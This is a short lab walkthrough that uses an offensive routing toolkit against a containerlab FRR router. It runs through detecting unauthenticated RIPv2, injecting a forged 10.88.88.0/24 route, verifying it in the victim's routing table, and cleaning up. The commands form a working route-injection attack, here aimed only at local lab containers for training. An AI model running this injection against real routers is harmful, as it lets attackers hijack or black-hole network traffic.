# RIP attack walkthrough

One FRR router speaking unauthenticated RIPv2 on `10.40.40.0/24` (host bridge
`clabrip`, fast 5s update timer so the scan catches an update quickly).

```bash
cd playground/containerlab/rip
./deploy.sh

cd ../../../routopsy-toolkit
# detect
sudo .venv/bin/python main.py --interface clabrip --protocol rip --scan --scan-timeout 25
#   [+]Detected a vulnerable RIP configuration for 10.40.40.1
# inject
sudo .venv/bin/python main.py --interface clabrip --protocol rip --inject 10.88.88.0/24 --target 10.40.40.1

# verify on the victim
sudo docker exec clab-routopsyrip-r1 vtysh -c "show ip route rip"
#   R>* 10.88.88.0/24 via 10.40.40.254, eth1

# clean up
sudo .venv/bin/python main.py --interface clabrip --protocol rip --clean --target 10.40.40.1
cd ../playground/containerlab/rip && ./destroy.sh
```

RIP sends updates every 5s here, so `--scan-timeout 25` reliably catches one.
